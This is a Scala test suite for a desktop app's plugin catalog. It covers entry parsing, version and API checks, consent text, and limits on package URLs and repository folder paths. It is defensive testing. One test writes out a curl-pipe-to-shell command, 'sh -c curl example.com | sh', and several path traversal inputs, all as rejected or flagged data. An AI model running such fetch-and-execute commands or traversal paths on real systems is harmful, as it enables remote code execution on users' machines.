package forge

import java.nio.file.Path

/** The catalog file: entries with packages, entries of the older form, and what the window shows for each. */
class PluginCatalogTest extends munit.FunSuite:
  private val sha = "ab" * 32
  private def packaged(more: String = "") =
    s"""{"id":"todo-list","name":"Todo list","version":"1.2.0","description":"TODOs.","api":"1.0","systems":[],
       |"access":"script","permissions":["files.read"],"runs":[],"needs":["Python 3"],
       |"package":{"url":"https://github.com/leralaine/aivrelon/releases/download/plugins/todo.aivpackage","sha256":"$sha","size":2048}$more}""".stripMargin

  private def entry(text: String): CatalogEntry =
    val read = PluginCatalog.parse(s"[$text]").toOption.get
    assertEquals(read.skipped, Vector.empty)
    read.entries.head

  test("an entry with a package has its version, API, access and needs") {
    val found = entry(packaged())
    assertEquals(found.version, Some("1.2.0"))
    assertEquals(found.api, Some(ApiVersion(1, 0)))
    assertEquals(found.access, PluginLevel.Script)
    assertEquals(found.permissions, Set(PluginPermission.ReadFiles))
    assertEquals(found.needs, Vector("Python 3"))
    assertEquals(
      found.source,
      CatalogOrigin.Package(
        "https://github.com/leralaine/aivrelon/releases/download/plugins/todo.aivpackage",
        sha,
        2048
      )
    )
    assert(found.described)
  }

  test("an entry of the older form still reads") {
    val found =
      entry("""{"id":"tidy-text","name":"Tidy text","repository":"https://github.com/a/b","ref":"v1.2.0"}""")
    assertEquals(found.source, CatalogOrigin.Repository("https://github.com/a/b", "v1.2.0"))
    assertEquals(found.version, None)
    assert(!found.described)
  }

  test("an entry that cannot be read is left out, the others stay") {
    val broken = Vector(
      packaged().replace(sha, "short"),
      packaged().replace("https://github.com", "http://github.com"),
      packaged().replace("\"script\"", "\"root\""),
      packaged().replace("files.read", "everything"),
      packaged().replace("\"systems\":[]", "\"systems\":[\"amiga\"]"),
      packaged().replace("\"version\":\"1.2.0\",", ""),
      """{"id":"Bad Id","name":"X","repository":"https://github.com/a/b","ref":"v1"}""",
      "42"
    )
    val read = PluginCatalog.parse((broken :+ packaged()).mkString("[", ",", "]")).toOption.get
    assertEquals(read.entries.map(_.id), Vector("todo-list"))
    assertEquals(read.skipped.size, broken.size)
  }

  test("packs and other kinds are not plugins and are left out quietly") {
    val read = PluginCatalog.parse(s"""[${packaged(",\"kind\":\"pack\"")}]""").toOption.get
    assertEquals(read, CatalogList(Vector.empty))
  }

  test("an id that is in the catalog twice is shown neither time") {
    val read = PluginCatalog.parse(s"[${packaged()},${packaged()}]").toOption.get
    assertEquals(read.entries, Vector.empty)
    assert(read.skipped.head.contains("more than once"), read)
  }

  test("an entry fits when the API and the system fit") {
    val found = entry(packaged())
    assertEquals(PluginCatalog.unfit(found, ApiVersion(1, 6), "mac"), None)
    assert(PluginCatalog.unfit(found.copy(api = Some(ApiVersion(1, 9))), ApiVersion(1, 6), "mac").exists(
      _.contains("Update aivrelon")
    ))
    assert(PluginCatalog.unfit(found.copy(api = Some(ApiVersion(2, 0))), ApiVersion(1, 6), "mac").isDefined)
    assert(PluginCatalog.unfit(found.copy(systems = Vector("windows")), ApiVersion(1, 6), "mac").exists(
      _.contains("not on mac")
    ))
  }

  test("the catalog marks what is installed and what has a newer version") {
    val found = entry(packaged())
    def state(installed: Option[String], api: ApiVersion = ApiVersion(1, 6)) =
      PluginCatalog.state(found, installed, api, "linux")
    assertEquals(state(None), CatalogState.Available)
    assertEquals(state(Some("1.2.0")), CatalogState.Installed("1.2.0"))
    assertEquals(state(Some("1.1.9")), CatalogState.UpdateAvailable("1.1.9", "1.2.0"))
    assertEquals(state(Some("1.10.0")), CatalogState.Installed("1.10.0"))
    assertEquals(
      state(Some("0.9.0"), ApiVersion(2, 0)),
      CatalogState.Unfit("It is made for the plugin API 1, this aivrelon has 2.")
    )
    assert(state(None, ApiVersion(2, 0)).isInstanceOf[CatalogState.Unfit])
    // An installed plugin that this aivrelon could not update is still shown as installed.
    val older = entry("""{"id":"todo-list","name":"T","repository":"https://github.com/a/b","ref":"v1"}""")
    assertEquals(PluginCatalog.state(older, Some("1.0.0")), CatalogState.Installed("1.0.0"))
  }

  test("versions are compared as numbers") {
    assert(PluginCatalog.newer("1.10.0", "1.9.9"))
    assert(PluginCatalog.newer("2.0.0", "1.99.99"))
    assert(!PluginCatalog.newer("1.0.0", "1.0.0"))
    assert(!PluginCatalog.newer("1.0", "0.9.0"))
  }

  test("the user sees what a plugin of the catalog may do before it is downloaded") {
    val found = entry(packaged())
    val text = PluginPage.entryConsent(found).mkString("\n")
    assert(text.contains(PluginPermission.ReadFiles.meaning), text)
    assert(text.contains("Python 3"), text)
    assert(text.contains("SHA-256"), text)
    assert(PluginPage.warning(found.access).exists(_.contains("script")))
    val full = found.copy(access = PluginLevel.FullAccess, permissions = Set(PluginPermission.Full))
    assert(PluginPage.warning(full.access).exists(_.contains("anything")))
    val runner = found.copy(permissions = Set(PluginPermission.Run), runs = Vector("git log"))
    assert(PluginPage.entryConsent(runner).exists(_.contains("git log")))
    assertEquals(PluginPage.entryDetails(found), "version 1.2.0 · Script · needs Python 3 · 2 KB")
  }

  test("the window explains an unreadable catalog") {
    val newer = PluginCatalog.nothingShown(Right(CatalogList(Vector.empty, Vector("x", "y"))))
    assert(newer.head.contains("Update aivrelon"), newer)
  }

  test("a package comes only from the releases of aivrelon") {
    val good = PluginCatalog.packages + "todo.aivpackage"
    assertEquals(PluginCatalog.packageUrlProblem(good), None)
    for url <- Vector(
        "https://example.com/todo.aivpackage",
        "https://github.com/someone/aivrelon/releases/download/plugins/todo.aivpackage",
        PluginCatalog.packages + "../v1.0.0/aivrelon-mac.dmg",
        PluginCatalog.packages + "todo.aivpackage?x=1",
        PluginCatalog.packages + "todo.aivpackage#x",
        PluginCatalog.packages + "a/b.aivpackage",
        PluginCatalog.packages
      )
    do
      assert(PluginCatalog.packageUrlProblem(url).nonEmpty, url)
      val read = PluginCatalog.parse(s"[${packaged().replace(good, url)}]")
      assert(read.exists(_.entries.isEmpty), s"$url: $read")
    // The download refuses such an address too, before any connection.
    intercept[RepositoryError](CatalogNetwork.github.download("https://example.com/x.aivpackage", Path.of("x"), 1))
  }

  test("an entry may name a folder of a repository") {
    val folder =
      """{"id":"todo-list","name":"Todo list","version":"1.0.0","api":"1.0","access":"script",
      |"permissions":["files.read"],"needs":["Python 3"],
      |"repository":"https://github.com/leralaine/aivrelon","ref":"main","path":"examples/plugins/todo-list"}""".stripMargin
    val found = entry(folder)
    assertEquals(
      found.source,
      CatalogOrigin.Folder("https://github.com/leralaine/aivrelon", "main", "examples/plugins/todo-list")
    )
    assert(found.described)
    assertEquals(
      PluginPage.entryDetails(found),
      "version 1.0.0 · Script · needs Python 3 · examples/plugins/todo-list at main"
    )
    for path <- Vector("../x", "a/../b", "/etc", "a//b", "a\\\\b", "a?b") do
      val read = PluginCatalog.parse(s"[${folder.replace("examples/plugins/todo-list", path)}]").toOption.get
      assertEquals(read.entries, Vector.empty, path)
    // Without its version and API a folder cannot say what the plugin may do.
    assert(PluginCatalog.parse(s"[${folder.replace("\"version\":\"1.0.0\",", "")}]").exists(_.entries.isEmpty))
  }

  test("an entry with a package and the fields for older aivrelon is read as a package") {
    val both = packaged(""","repository":"https://github.com/leralaine/aivrelon","ref":"newer-aivrelon-needed.lock"""")
    assert(entry(both).source.isInstanceOf[CatalogOrigin.Package])
  }

  test("an update asks again when it runs other programs or needs more, even with the same permissions") {
    val installed = PluginManifest.parse(
      """{"id":"kit","name":"Kit","version":"1.0.0","api":1,"commands":[{"id":"h","title":"H","run":["git","log"]}]}"""
    ).toOption.get
    val same = entry(packaged()).copy(
      id = "kit",
      access = PluginLevel.Simple,
      permissions = Set(PluginPermission.Run),
      runs = Vector("git log"),
      needs = Vector("git")
    )
    assert(!PluginPage.asksMore(same, Some(installed), covered = true))
    assert(PluginPage.asksMore(
      same.copy(runs = Vector("sh -c curl example.com | sh")),
      Some(installed),
      covered = true
    ))
    assert(PluginPage.asksMore(same.copy(needs = Vector("git", "curl")), Some(installed), covered = true))
    assert(PluginPage.asksMore(same, Some(installed), covered = false))
    assert(PluginPage.asksMore(same, None, covered = true))
  }
